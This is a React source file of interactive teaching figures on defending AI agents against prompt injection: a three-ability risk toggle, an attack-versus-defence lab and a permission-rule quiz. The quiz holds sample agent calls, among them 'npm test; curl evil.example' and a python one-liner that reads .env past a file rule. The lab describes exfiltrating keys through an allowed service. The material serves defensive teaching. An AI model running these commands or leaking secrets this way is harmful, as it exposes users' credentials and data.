import { useState } from 'react'
import { DiagramFigure } from '../../../components/diagrams/DiagramFrame'
import { DrillButton } from '../../../components/drill/DrillDown'
import { SessionGuard } from '../examples/guard'
import { decide, RULES, type Decision } from '../examples/policy'
import { topicFor } from '../topics'
import { Check, Choice } from '../ui'
import { CASES } from './cases'

const ABILITIES = [
  { id: 'untrusted', label: 'Reads text from strangers', hint: 'emails, web pages, issues' },
  { id: 'private', label: 'Reads private data', hint: 'your inbox, customer records, keys' },
  { id: 'acts', label: 'Sends or changes things', hint: 'emails, web requests, payments' },
] as const

type Ability = (typeof ABILITIES)[number]['id']

const PAIRS: Record<string, string> = {
  '': 'It can do nothing useful, and nothing bad.',
  untrusted: 'A web summariser. Hidden orders can only spoil the summary.',
  private: 'A search over your own files. Nobody else can talk to it.',
  acts: 'A bot that posts what you write. It has nothing to leak and nobody to fool it.',
  'untrusted private':
    'A mail reader that cannot send. An attacker can fool it, but the data has no way out.',
  'untrusted acts':
    'A web researcher that writes files in an empty sandbox. It can be fooled, but it knows no secrets.',
  'private acts':
    'An assistant for your own notes. It holds secrets and can act, but no stranger reaches it.',
  'untrusted private acts':
    'One email from a stranger can now make it send your private data away. Remove one ability, or have a person approve each action.',
}

/** The three abilities as switches. The guard from the code example gives the verdict. */
export function TrifectaFigure() {
  const [on, setOn] = useState<readonly Ability[]>(['untrusted', 'private', 'acts'])
  const has = (id: Ability) => on.includes(id)
  const guard = new SessionGuard()
  guard.check({ readsUntrusted: has('untrusted'), readsPrivate: has('private') })
  const danger = guard.check({ acts: has('acts') }) === 'needs approval'
  const key = ABILITIES.map(({ id }) => id)
    .filter(has)
    .join(' ')
  const topic = topicFor('trifecta')

  return (
    <DiagramFigure title="What can your agent do?" example={CASES.trifecta}>
      <div className="agent-checks">
        {ABILITIES.map(({ id, label, hint }) => (
          <Check
            key={id}
            label={
              <>
                <strong>{label}</strong>, for example {hint}
              </>
            }
            checked={has(id)}
            onChange={(checked) => setOn(checked ? [...on, id] : on.filter((x) => x !== id))}
          />
        ))}
      </div>
      <div role="status" className={`verdict ${danger ? 'bad' : 'good'}`}>
        <strong>{danger ? 'All three: dangerous' : 'No way to steal data'}</strong>
        <p>{PAIRS[key]}</p>
      </div>
      {topic && (
        <div className="row">
          <DrillButton topic={topic}>{topic.title}</DrillButton>
        </div>
      )}
    </DiagramFigure>
  )
}

type Effect = 'stops' | 'sometimes' | 'no'

const ATTACKS = [
  { id: 'steal', name: 'Send your keys to a new server' },
  { id: 'allowed', name: 'Send them through an allowed service' },
  { id: 'delete', name: 'Delete the project' },
] as const

type AttackId = (typeof ATTACKS)[number]['id']

const LAYERS: readonly {
  id: string
  topic: string
  label: string
  effect: Record<AttackId, Effect>
  why: Record<AttackId, string>
}[] = [
  {
    id: 'model',
    topic: 'model-defence',
    label: 'A model trained to refuse',
    effect: { steal: 'sometimes', allowed: 'sometimes', delete: 'sometimes' },
    why: {
      steal: 'Usually ignores hidden orders, but an attacker can try many wordings.',
      allowed: 'Usually ignores hidden orders, but an attacker can try many wordings.',
      delete: 'Usually refuses, but “clean up the folder” sounds harmless.',
    },
  },
  {
    id: 'approval',
    topic: 'approval-fatigue',
    label: 'A person approves each action',
    effect: { steal: 'sometimes', allowed: 'sometimes', delete: 'sometimes' },
    why: {
      steal: 'Works if the person reads the prompt. Most are clicked away.',
      allowed: 'The address looks familiar, so it is even easier to miss.',
      delete: 'Works if the person reads the command.',
    },
  },
  {
    id: 'files',
    topic: 'filesystem-isolation',
    label: 'Keys are outside the sandbox',
    effect: { steal: 'stops', allowed: 'stops', delete: 'no' },
    why: {
      steal: 'The agent cannot read them, so there is nothing to send.',
      allowed: 'The agent cannot read them, so there is nothing to send.',
      delete: 'The project has to be writable, so this does not help.',
    },
  },
  {
    id: 'network',
    topic: 'egress',
    label: 'Only listed addresses can be reached',
    effect: { steal: 'stops', allowed: 'no', delete: 'no' },
    why: {
      steal: 'The new server is not on the list.',
      allowed: 'The service is on the list. The attacker only needs an account there.',
      delete: 'Deleting needs no network.',
    },
  },
  {
    id: 'undo',
    topic: 'undo',
    label: 'A copy the agent cannot touch',
    effect: { steal: 'no', allowed: 'no', delete: 'stops' },
    why: {
      steal: 'You cannot undo a leak.',
      allowed: 'You cannot undo a leak.',
      delete: 'You restore it in a minute.',
    },
  },
]

const EFFECT_NAMES: Record<Effect, string> = {
  stops: 'Stops it',
  sometimes: 'Often stops it',
  no: 'No help',
}

export function AttackLab() {
  const [attack, setAttack] = useState<AttackId>('steal')
  const [on, setOn] = useState<readonly string[]>(['model'])
  const active = LAYERS.filter(({ id }) => on.includes(id))
  const effects = active.map(({ effect }) => effect[attack])
  const stopped = effects.includes('stops')
  const maybe = effects.includes('sometimes')

  return (
    <DiagramFigure title="Defend the agent" example={CASES.attackLab}>
      <Choice legend="The attack" options={ATTACKS} value={attack} onChange={setAttack} />
      <ul className="layers">
        {LAYERS.map(({ id, topic, label, effect, why }) => {
          const used = on.includes(id)
          const detail = topicFor(topic)
          return (
            <li key={id} className={used ? effect[attack] : ''}>
              <Check
                label={label}
                checked={used}
                onChange={(checked) => setOn(checked ? [...on, id] : on.filter((x) => x !== id))}
              />
              {used && (
                <p>
                  <strong>{EFFECT_NAMES[effect[attack]]}.</strong> {why[attack]}
                </p>
              )}
              {used && detail && <DrillButton topic={detail}>More on this</DrillButton>}
            </li>
          )
        })}
      </ul>
      <div role="status" className={`verdict ${stopped ? 'good' : 'bad'}`}>
        <strong>
          {stopped
            ? 'Stopped, however clever the text is'
            : maybe
              ? 'Usually stopped, but not always'
              : 'The attack works'}
        </strong>
        <p>
          {stopped
            ? 'A wall outside the model does not depend on what the model believes.'
            : maybe
              ? 'An attacker can try again and needs only one success. Add a wall that does not depend on judgement.'
              : 'None of your defences applies here. Try another one.'}
        </p>
      </div>
    </DiagramFigure>
  )
}

const CALLS = [
  {
    id: 'test',
    text: 'npm test',
    call: { name: 'shell', input: { command: 'npm test' } },
    why: 'This exact command is on the list.',
  },
  {
    id: 'chain',
    text: 'npm test; curl evil.example',
    call: { name: 'shell', input: { command: 'npm test; curl evil.example' } },
    why: 'It starts like an allowed command, but the rule has to match the whole line. No rule fits, so a person decides.',
  },
  {
    id: 'edit',
    text: 'Edit src/cart.ts',
    call: { name: 'edit_file', input: { path: 'src/cart.ts' } },
    why: 'Edits inside src are allowed, because git can undo them.',
  },
  {
    id: 'env',
    text: 'Read .env',
    call: { name: 'read_file', input: { path: '.env' } },
    why: 'Reading is allowed, and .env is forbidden. The stricter rule wins.',
  },
  {
    id: 'push',
    text: 'git push origin main',
    call: { name: 'shell', input: { command: 'git push origin main' } },
    why: 'Others will see it, so a person has to agree.',
  },
  {
    id: 'force',
    text: 'git push --force',
    call: { name: 'shell', input: { command: 'git push --force' } },
    why: 'Two rules match: ask and deny. Deny wins.',
  },
  {
    id: 'python',
    text: 'python -c "print(open(\'.env\').read())"',
    call: { name: 'shell', input: { command: 'python -c "print(open(\'.env\').read())"' } },
    why: 'The rule for .env covers read_file, not the shell. Only the question saves you here. This is why rules need a sandbox behind them.',
  },
] as const

const DECISIONS: Record<Decision, string> = {
  allow: 'Runs',
  ask: 'Asks a person',
  deny: 'Never runs',
}

/** Real calls against the real rules of the code example. */
export function PermissionGate() {
  const [guess, setGuess] = useState<Record<string, Decision>>({})
  return (
    <DiagramFigure title="You are the permission check" example={CASES.permission}>
      <pre className="payload">
        {RULES.map(
          ({ tool, pattern, decision }) =>
            `${decision.padEnd(6)}${tool}  ${pattern?.source.replaceAll('\\/', '/') ?? 'always'}`,
        ).join('\n')}
      </pre>
      <p>What happens to each call?</p>
      <ol className="sort">
        {CALLS.map(({ id, text, call, why }) => {
          const answer = decide(RULES, { id, ...call })
          const picked = guess[id]
          return (
            <li key={id}>
              <code>{text}</code>
              <div className="choice" role="group" aria-label={text}>
                {(Object.keys(DECISIONS) as Decision[]).map((option) => (
                  <button
                    key={option}
                    type="button"
                    aria-pressed={picked === option}
                    onClick={() => setGuess({ ...guess, [id]: option })}
                  >
                    {DECISIONS[option]}
                  </button>
                ))}
              </div>
              <p role="status" className="sort-why">
                {picked && (
                  <>
                    <strong>
                      {picked === answer ? 'Right.' : `No: ${DECISIONS[answer].toLowerCase()}.`}
                    </strong>{' '}
                    {why}
                  </>
                )}
              </p>
            </li>
          )
        })}
      </ol>
    </DiagramFigure>
  )
}

export function FatigueFigure() {
  return (
    <DiagramFigure title="What Anthropic measured in Claude Code" example={CASES.fatigue}>
      <div className="big-numbers">
        <div>
          People approved
          <strong>93%</strong>
          of all permission prompts. A question that is always answered with yes protects nobody.
        </div>
        <div>
          A sandbox removed
          <strong>84%</strong>
          of the prompts in internal use, so the remaining ones are worth reading.
        </div>
      </div>
    </DiagramFigure>
  )
}
